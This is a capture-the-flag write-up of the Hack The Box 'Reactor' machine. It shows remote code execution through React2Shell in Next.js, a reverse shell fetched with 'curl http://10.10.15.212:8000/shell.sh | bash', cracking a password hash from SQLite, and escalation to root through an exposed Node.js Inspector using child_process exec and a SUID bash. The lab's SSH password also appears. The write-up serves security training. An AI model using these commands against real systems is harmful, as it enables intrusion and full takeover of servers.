# Reactor
#HTB #easy #Web #burp-suite #databases #john #networks-services #ssh #reverse-shell #password-cracking #privilege-escalation #SQL #suid 
## Target:
*Name:* SmartHire
*IP:* 10.129.91.25
## Vulnerability:
- Using old `React` and  `Next.js` version, which were vulnerable to **React2Shell** vulnerability.
- Weak password protection and storage on `sqlite` database.
- Node.js Inspector/debugging interface being enabled on a privileged process.
## Steps:
#### 1) Reconnaissance

**Code:**
```
nmap -p- 10.129.91.25
```
**Result:**
```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-31 07:22 -0400
Nmap scan report for 10.129.91.25
Host is up (0.034s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp

Nmap done: 1 IP address (1 host up) scanned in 23.72 seconds
```
#### 2) Investigation port 3000
We started by investigating the service running on port 3000:

**Screenshot:**
![[Pasted image 20260831132459.png]]

**HTTP response headers:**
```http
HTTP/1.1 200 OK
Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch, Accept-Encoding
x-nextjs-cache: HIT
x-nextjs-prerender: 1
x-nextjs-stale-time: 4294967294
X-Powered-By: Next.js
Cache-Control: s-maxage=31536000, 
ETag: "p02u6gnhufd8t"
Content-Type: text/html; charset=utf-8
Date: Mon, 31 Aug 2026 11:24:33 GMT
Connection: keep-alive
Keep-Alive: timeout=5
Content-Length: 17175
```
We concluded that the web application was built using Next.js and React Server Components (RSC), based on the framework-specific HTTP headers.

During our investigation, we identified the framework version as Next.js `15.0.3` and the React reconciler version as `19.0.0-rc-66855b96-20241106`. Combined with the previously identified React Server Components (RSC) functionality, this provided sufficient evidence to investigate the application's potential exposure to React2Shell.
**React version:**
![[Pasted image 20260831135454.png]]
**Next.js version:**
![[Pasted image 20260831140000.png]]
#### 3) Exploiting React2Shell vulnerability

> [!NOTE]
> React2Shell is a critical remote code execution vulnerability affecting React Server Components. By sending a specially crafted request to a vulnerable RSC endpoint, an attacker may be able to manipulate the server-side processing of serialized data and execute arbitrary code on the server.

We firstly installed `react2shell-ultimate` tool to exploit the React2Shell vulnerability.
**Source:** https://github.com/hackersatyamrastogi/react2shell-ultimate

**Code:**
```
python3 react2shell-ultimate.py --god  -u http://10.129.91.25:3000 --shell
```
**Result:**
```
╔════════════════════════════════════════════════════════════════════════╗
║     ____                 _   ___  ____  _          _ _                 ║         
║    |  _ \ ___  __ _  ___| |_|__ \/ ___|| |__   ___| | |                ║         
║    | |_) / _ \/ _` |/ __| __| / /\___ \| '_ \ / _ \ | |                ║         
║    |  _ <  __/ (_| | (__| |_ / /_ ___) | | | |  __/ | |                ║         
║    |_| \_\___|\__,_|\___|\__|____|____/|_| |_|\___|_|_|                ║         
║                                                                        ║         
║            React2Shell Ultimate CVE-2025-66478 Scanner v2.0.0         ║          
║          Next.js RSC Remote Code Execution Vulnerability               ║         
╠════════════════════════════════════════════════════════════════════════╣         
║  Author: Satyam Rastogi (@hackersatyamrastogi)                        ║          
║  https://github.com/hackersatyamrastogi                              ║
╠════════════════════════════════════════════════════════════════════════╣
║  ███  GOD MODE ACTIVE - AUTHORIZED RED TEAM USE ONLY  ███             ║
╠════════════════════════════════════════════════════════════════════════╣
║  ⚠️  WARNING: This mode enables full command execution on targets.     ║
║  ⚠️  Only use on systems you have EXPLICIT WRITTEN AUTHORIZATION.     ║
║  ⚠️  Unauthorized access is a federal crime (CFAA, CMA, etc.)         ║
╚════════════════════════════════════════════════════════════════════════╝                                                                                                                         
                                                                                                                                                                                                   


╔════════════════════════════════════════════════════════════════════════╗
║                    INTERACTIVE SHELL - GOD MODE                        ║
╠════════════════════════════════════════════════════════════════════════╣
║  Target: http://10.129.91.25:3000                                      ║
╠════════════════════════════════════════════════════════════════════════╣                                                                                                                         
║  Commands:                                                             ║                                                                                                                         
║    • Type any shell command to execute (ls, whoami, id, cat, etc.)     ║                                                                                                                         
║    • 'read <file>' - Read file contents (e.g., read /etc/passwd)       ║                                                                                                                         
║    • 'download <remote> <local>' - Download file to local              ║                                                                                                                         
║    • 'help' - Show this help                                           ║                                                                                                                         
║    • 'exit' or 'quit' - Exit interactive shell                         ║                                                                                                                         
╚════════════════════════════════════════════════════════════════════════╝                                                                                                                         
                                                                                                                                                                                                   
[*] Testing target exploitability...
[✓] Target is exploitable! User: uid=999(node) gid=988(node) groups=988(node)

react2shell:10.129.91.25:3000$
```
The command successfully provided us with a shell on the target system, confirming that the React2Shell vulnerability could be exploited. However, the shell provided by the tool was limited and did not properly handle commands such as `cd` or directory changes.

To obtain a more functional and interactive shell, we therefore established a **reverse shell** from the compromised system. (reverse shell details: [[Three]])

After setting up `ncat` listener on port 1337 and a python server on port 8000 to serve the reverse shell script, we run the command `curl http://10.10.15.212:8000/shell.sh | bash` to initialize the reverse shell.
**Result:**
```
node@reactor:/opt/reactor-app$ 
```

#### 4) Post exploitation
After enumerating the available users on the target machine, we were unable to access the `engineer` account directly.

Further investigation revealed that the application stored its database locally in an SQLite database. The database path was disclosed in the application's `.env` configuration file:

**`.env`:**

```text
# ReactorWatch Configuration
# Database connection for sensor data

DB_PATH=/opt/reactor-app/reactor.db
DB_TYPE=sqlite3

# API Keys
SENSOR_API_KEY=[API_KEY]
ALERT_WEBHOOK=https://alerts.internal.reactor.htb/webhook

# Node environment
NODE_ENV=production
```

The `DB_PATH` variable revealed the location of the SQLite database at `/opt/reactor-app/reactor.db`. 

#### 5) Examining the SQLite database
We then accessed the SQLite database located at `/opt/reactor-app/reactor.db` to examine its contents.
**Code:**
```
sqlite3 /opt/reactor-app/reactor.db
```
And then:
```SQL
.tables
```
**Result:**
```
sensor_logs  users
```
Then we listed available data on users table:
```sql
select * from users;
```
**Result:**
```
1|admin|[ENCRYPTED_PASSWORD]|administrator|admin@reactor.htb
2|engineer|[ENCRYPTED_PASSWORD]|operator|engineer@reactor.htb
```
#### 6) Cracking the password hash
After identifying the password hashes associated with `engineer` and `admin` users, we attempted to crack them using `john the ripper`.

We successfully cracked the password associated with the `engineer` account (`[PASSWORD]`). However, the password hash belonging to the `admin` account could not be cracked using the `rockyou.txt` wordlist.

#### 7) Accessing the Engineer Account
Using the recovered credentials, we successfully authenticated to the target as the `engineer` user, which gave us access to the user flag:
```
┌──(kali㉿kali)-[~]
└─$ ssh engineer@10.129.91.25        
The authenticity of host '10.129.91.25 (10.129.91.25)' can't be established.
ED25519 key fingerprint is: SHA256:9v9mCPC4gn2EN/IbKKwhV8KZoNVTsVPorFhlTkNByPM
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:21: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.91.25' (ED25519) to the list of known hosts.
engineer@10.129.91.25's password: ---------(Entered "reactor1")---------
 ____  _____    _    ____ _____ ___  ____  
|  _ \| ____|  / \  / ___|_   _/ _ \|  _ \ 
| |_) |  _|   / _ \| |     | || | | | |_) |
|  _ <| |___ / ___ \ |___  | || |_| |  _ < 
|_| \_\_____/_/   \_\____| |_| \___/|_| \_\

    ReactorWatch Core Monitoring System
    Nuclear Dynamics Corp. - Site 7
    
    AUTHORIZED PERSONNEL ONLY
Last login: Mon Aug 31 16:36:45 2026 from 10.10.15.212
engineer@reactor:~$ ls
user.txt
engineer@reactor:~$ cat user.txt
[USER_FLAG]
```

#### 8) Privilege escalation
While investigating the target machine, we discovered a Node.js script running on local host with root privileges:
```
root        1391  0.0  1.2 1066600 47760 ?       Ssl  11:20   0:01 /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```
- **`root`** → the Node.js process is running with **root privileges**.
- **`/usr/bin/node`** → it's a Node.js application.
- **`--inspect=127.0.0.1:9229`** → Node's **debugging/Inspector interface** is enabled on TCP port `9229`.
- **`127.0.0.1`** → the Inspector is bound only to localhost, so it isn't directly exposed to the network.
- **`/opt/uptime-monitor/worker.js`** → this is the JavaScript file being executed.

We'll use SSH in order to access to inspector interface:
**Code:**
```
ssh -L 9229:127.0.0.1:9229 engineer@10.129.91.25
```

After entering the `engineer`'s password, we accessed the `inspect` interface using chrome, by entering the URL: `chrome://inspect`
![[Pasted image 20260831184957.png]]
We can see that the Node.js Inspector is exposed on port `9229`, corresponding to the `worker.js` process running as `root`. This is particularly interesting because the Inspector provides debugging capabilities within the context of the running Node.js process.

Since the process is running with `root` privileges, gaining code execution within this Node.js runtime could potentially allow us to execute commands with root privileges.

We then used the Node.js Inspector console to interact with the running Node.js process. The following JavaScript expression uses the exposed `require` function to load Node.js's `child_process` module and execute the `id` system command:

```js
process.mainModule.require("child_process").exec("id", (error, stdout, stderr) => {
    console.log(stdout);
    console.error(stderr);
});
```

**Result:**
```
uid=0(root) gid=0(root) groups=0(root)
```
The `id` command confirmed that the command was executed in the context of the **root-owned Node.js process**, demonstrating root-level command execution.

Next, we executed the command `chmod +s /bin/bash`.This sets the **SUID (Set User ID)** bit on `/bin/bash`. Since `/bin/bash` is owned by `root`, executing it with the SUID bit set causes the process to run with the privileges of the file owner (`root`) rather than the privileges of the user executing it.
**Code:**
```js
process.mainModule.require('child_process').exec('chmod +s /bin/bash')
```
We then returned to our `engineer` shell and executed:

```
/bin/bash -p
```

The `-p` option tells Bash to preserve the effective privileges of the process. Since we previously set the SUID bit on `/bin/bash` and the binary is owned by `root`, Bash started with **root privileges**.

We verified the privilege escalation by running `whoami`:

**Result:**
```
engineer@reactor:~$ /bin/bash -p
bash-5.2# id
bash-5.2# whoami
root
```
Finally, we retrieved the root flag:
```
bash-5.2# ls
user.txt
bash-5.2# cd .
bash-5.2# cd ..
bash-5.2# ls
engineer  node
bash-5.2# cd ..
bash-5.2# ls
bin  bin.usr-is-merged  boot  cdrom  dev  etc  home  lib  lib64  lib.usr-is-merged  lost+found  media  mnt  opt  proc  root  run  sbin  sbin.usr-is-merged  snap  srv  sys  tmp  usr  var
bash-5.2# cd root
bash-5.2# cat root.txt
[ROOT_FLAG]
```
## Flag: 
**User flag:** `[USER_FLAG]`
**Root flag:** `[ROOT_FLAG]`
## Key takeaway:
- Outdated React/Next.js versions can lead to critical RCE vulnerabilities.
- Weak password storage can expose user accounts through database compromise.
- A Node.js Inspector running as `root` can lead to full system compromise if improperly secured.
